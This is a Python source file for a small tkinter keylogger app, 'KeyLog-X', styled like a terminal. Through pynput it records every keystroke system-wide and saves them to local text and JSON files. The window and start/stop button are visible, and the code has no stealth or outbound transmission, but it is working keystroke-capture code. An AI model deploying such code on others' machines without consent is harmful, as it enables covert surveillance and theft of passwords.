import tkinter as tk
from tkinter import messagebox
from pynput import keyboard
import json
import threading
import os

# --- Configuration & Styling ---
DARK_BG = "#121212"
ACCENT_GREEN = "#00FF41"  # Matrix/Terminal Green
TEXT_COLOR = "#E0E0E0"
FONT_MAIN = ("Courier New", 12, "bold")

class KeyloggerApp:
    def __init__(self, root):
        self.root = root
        self.root.title("KeyLog-X // Prototyping")
        self.root.geometry("400x300")
        self.root.configure(bg=DARK_BG)
        
        self.key_list = []
        self.is_running = False
        self.key_strokes = ""
        self.listener = None

        self.setup_ui()

    def setup_ui(self):
        # Title Label
        self.lbl_title = tk.Label(
            self.root, text="[ SYSTEM MONITOR ]", 
            bg=DARK_BG, fg=ACCENT_GREEN, font=("Courier New", 16, "bold")
        )
        self.lbl_title.pack(pady=20)

        # Status Indicator
        self.lbl_status = tk.Label(
            self.root, text="STATUS: STANDBY", 
            bg=DARK_BG, fg="white", font=FONT_MAIN
        )
        self.lbl_status.pack(pady=10)

        # Action Button
        self.btn_toggle = tk.Button(
            self.root, text="INITIALIZE LOGGING", 
            command=self.toggle_logger,
            bg=ACCENT_GREEN, fg="black", font=FONT_MAIN,
            activebackground="white", width=20, relief="flat"
        )
        self.btn_toggle.pack(pady=30)

    def update_txt_file(self):
        with open('logs.txt', 'w') as f:
            f.write(self.key_strokes)

    def update_json_file(self):
        with open('logs.json', 'w') as f:
            json.dump(self.key_list, f, indent=4)

    def on_press(self, key):
        try:
            k = key.char # alphanumeric keys
        except AttributeError:
            k = str(key) # special keys

        self.key_list.append({"event": "pressed", "key": k})
        self.key_strokes += k
        self.update_json_file()
        self.update_txt_file()

    def on_release(self, key):
        if key == keyboard.Key.esc:
            # Stop listener via ESC key if desired, or keep running
            return False

    def toggle_logger(self):
        if not self.is_running:
            self.is_running = True
            self.lbl_status.config(text="STATUS: ACTIVE", fg=ACCENT_GREEN)
            self.btn_toggle.config(text="STOP SESSION", bg="#FF3131")
            
            # Run the listener in a separate thread so GUI doesn't freeze
            self.listener = keyboard.Listener(on_press=self.on_press, on_release=self.on_release)
            self.listener.start()
        else:
            self.is_running = False
            self.lbl_status.config(text="STATUS: STANDBY", fg="white")
            self.btn_toggle.config(text="INITIALIZE LOGGING", bg=ACCENT_GREEN)
            if self.listener:
                self.listener.stop()
            messagebox.showinfo("Session Saved", "Logs exported to logs.json and logs.txt")

if __name__ == "__main__":
    root = tk.Tk()
    app = KeyloggerApp(root)
    root.mainloop()